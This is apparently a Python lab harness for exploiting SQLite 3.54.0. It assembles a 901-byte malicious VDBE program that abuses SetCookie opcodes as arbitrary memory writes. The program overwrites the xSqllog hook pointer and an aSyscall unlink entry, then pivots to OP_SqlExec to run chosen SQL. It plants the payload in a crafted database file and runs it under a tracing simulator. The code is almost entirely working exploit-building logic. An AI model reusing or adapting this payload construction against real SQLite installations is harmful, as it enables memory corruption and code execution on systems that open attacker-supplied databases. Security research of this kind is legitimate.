#!/usr/bin/env python3
"""exp_temp.py - temp-hijack-lab experiments (Linux x86_64, SQLite 3.54.0, lab only).

Two kinds of runs:
  * plain  : tprobe (pristine amalgamation, O_TMPFILE disabled = Darwin parity):
             which SQL creates a temp file (etilqs_...), what happens when the
             unlink is blocked (LD_PRELOAD stand-in for the aSyscall hijack).
  * harn   : sim_temp (same montage as agents/sqllog-lab: 901-byte VdbeOp
             payload in the hijacked VDBE's aOp, pivot SetCookie P1=2 P2=301,
             xSqllog/pSqllogArg window, optional 8-byte write of
             aSyscall[16].pCurrent, text in nb_sql_text, OP_SqlExec, OP_Halt).
             SQL text budget: 7 dwords max (27 chars) with xSqllog; 5 dwords
             (19 chars) with xSqllog + aSyscall write; 9 dwords (35 chars)
             with the aSyscall write only.
"""
import argparse, os, shutil, subprocess, sys
import common, gen_ff, gen_ff_big
import mkprog
from mkprog import op, check_framing

ARG_DEFAULT = 0x1122334455667788


def bswap32(v):
    return int.from_bytes((v & 0xffffffff).to_bytes(4, 'big'), 'little')


def make_payload(T, xsqllog, pArg, sql_text, asys=None, halt_rc=0, halt_p2=0, buf=None):
    """Build the 901-byte payload.
    xsqllog=None      -> do not write xSqllog/pSqllogArg (saves 4 dwords)
    asys=(slot,val)   -> write 8 bytes `val` at static address `slot`
                         (slot must be 8-aligned; written as 2 SetCookie dwords)
    """
    dwords = {}
    order = []
    if asys is not None:
        slot, val = asys
        diff = slot - T
        assert diff % 4 == 0, (hex(slot), hex(T))
        p2 = diff // 4
        assert -2**31 <= p2 < 2**31
        dwords[p2] = val & 0xffffffff
        dwords[p2 + 1] = (val >> 32) & 0xffffffff
        order += [p2 + 1, p2]          # high first, then low
    if xsqllog is not None:
        dwords[4] = xsqllog & 0xffffffff
        dwords[5] = xsqllog >> 32
        dwords[6] = pArg & 0xffffffff
        dwords[7] = pArg >> 32
        order += [7, 6, 5, 4]
    sb = bytes(sql_text, 'ascii') + b'\x00'
    n4 = (len(sb) + 3) // 4
    sb = sb.ljust(n4 * 4, b'\x00')
    ops = [op('Goto', p2=8) for _ in range(8)]
    ops.append(op('SetCookie', p1=2, p2=301, p3=bswap32((T - 36) & 0xffffffff)))
    for i in order:
        ops.append(op('SetCookie', p1=2, p2=i, p3=bswap32(dwords[i])))
    assert buf is not None and buf & 3 == 0
    for k in range(n4):
        off = buf + 4 * k
        diff = off - T
        assert diff % 4 == 0
        p2 = diff // 4
        assert -2**31 <= p2 < 2**31
        w = int.from_bytes(sb[4 * k:4 * k + 4], 'little')
        ops.append(op('SetCookie', p1=2, p2=p2, p3=bswap32(w)))
    ops.append(op('SqlExec', p1=0, p2=0, p3=0, p4type=-1, p4=buf))
    ops.append(op('Halt', p1=halt_rc, p2=halt_p2))
    nslots = 8 + 1 + len(order) + n4 + 2
    return mkprog.make_payload(ops), nslots, n4


def run_harn(tag, sql_text, xsqllog=False, pArg=ARG_DEFAULT, asys=None, bigrows=None,
             block_unlink=False, asys_env=False, quiet=False, preload=None, env_extra=None,
             no_tmpdir=False):
    pa = common.probe()
    T = pa['xlog']
    assert pa['xsqllog'] == T + 0x10 and pa['psqllogarg'] == T + 0x18
    target = pa['target'] if xsqllog else None
    slot = pa['asys_unlink_slot']
    pay, nslots, n4 = make_payload(T, target, pArg, sql_text, asys=asys, buf=pa['sql_text'])
    ok, est, out = check_framing(pay)
    if not quiet:
        print('T=%#x asys_unlink_slot=%#x ret_nonzero=%#x sql=%r len=%d n4=%d slots=%d framing=%s est=%d'
              % (T, slot, pa['ret_nonzero'], sql_text, len(sql_text), n4, nslots, ok, est))
    if nslots > 22:
        print('WARNING: %d slots > 22 (payload 901 bytes)' % nslots)
    src = os.path.join(common.WORK, 'src_%s.db' % tag)
    db = os.path.join(common.WORK, '%s.db' % tag)
    outdb = os.path.join(common.WORK, 'o%s.db' % tag)
    common.gen_pw.build(src, pay, 42, 1016, None)
    if bigrows is None:
        gen_ff.build(src, db, [])
    else:
        gen_ff_big.build(src, db, [], nrows=bigrows)
    if os.path.isdir(common.TMPD):
        for f in os.listdir(common.TMPD):
            os.remove(os.path.join(common.TMPD, f))
    else:
        os.makedirs(common.TMPD)
    trace = os.path.join(common.HERE, 'logs', '%s.trace' % tag)
    if os.path.exists(trace):
        os.remove(trace)
    if preload is None:
        preload = common.PRELOAD_BLOCK if block_unlink else common.PRELOAD_TRACE
    env = dict(os.environ, NB_SQLLOG_TRACE='1' if xsqllog else '0', NB_SETCOOKIE='1', NB_FTSTAB='1',
               NB_JOP_TRACE='1', NB_JOP_MAX='4', NB_TEMP_TRACE='1',
               TH_LOG=trace, LD_PRELOAD=preload)
    if no_tmpdir:
        env.pop('TMPDIR', None)
    else:
        env['TMPDIR'] = common.TMPD
    if asys_env:
        env['NB_TEMP_ASYS'] = '1'
    if env_extra:
        env.update(env_extra)
    p = subprocess.run([common.SIM, 'run', db, outdb], capture_output=True, text=True,
                       env=env, timeout=180)
    open(os.path.join(common.HERE, 'logs', '%s.out' % tag), 'w').write(p.stdout)
    open(os.path.join(common.HERE, 'logs', '%s.err' % tag), 'w').write(p.stderr)
    files = []
    if os.path.isdir(common.TMPD):
        for f in sorted(os.listdir(common.TMPD)):
            files.append((f, os.path.getsize(os.path.join(common.TMPD, f))))
    if not quiet:
        print('=== %s exit=%d files=%s' % (tag, p.returncode, files))
        keys = ('NBSQL_TRACE', 'NBSQL_HOOK', 'NBSQL_SUMMARY', 'NBTEMP_', 'NBSEGV ', 'VACUUM main INTO')
        for l in (p.stdout + '\n' + p.stderr).splitlines():
            if any(k in l for k in keys):
                print('  ', l[:260])
    return dict(exit=p.returncode, files=files, out=p.stdout, err=p.stderr, pa=pa, slots=nslots, n4=n4)


if __name__ == '__main__':
    ap = argparse.ArgumentParser()
    ap.add_argument('tag')
    ap.add_argument('--sql', required=True)
    ap.add_argument('--xsqllog', action='store_true')
    ap.add_argument('--arg', type=lambda x: int(x, 0), default=ARG_DEFAULT)
    ap.add_argument('--asys', action='store_true', help='write aSyscall[16].pCurrent := nb_ret_nonzero')
    ap.add_argument('--asys-env', action='store_true', help='set the slot at startup (sim only)')
    ap.add_argument('--block', action='store_true', help='LD_PRELOAD block-unlink instead of trace')
    ap.add_argument('--big-n', type=int, default=0, help='add tables b(x,y), c(x,y) with N rows each')
    ap.add_argument('--big-len', type=int, default=200, help='text length of each row of b/c')
    ap.add_argument('--no-tmpdir', action='store_true', help='unset TMPDIR (default dir /var/tmp)')
    a = ap.parse_args()
    pa = common.probe()
    asys = (pa['asys_unlink_slot'], pa['ret_nonzero']) if a.asys else None
    big = [(i, 'A' * a.big_len) for i in range(a.big_n)] if a.big_n else None
    run_harn(a.tag, a.sql, xsqllog=a.xsqllog, pArg=a.arg, asys=asys, bigrows=big,
             block_unlink=a.block, asys_env=a.asys_env, no_tmpdir=a.no_tmpdir)
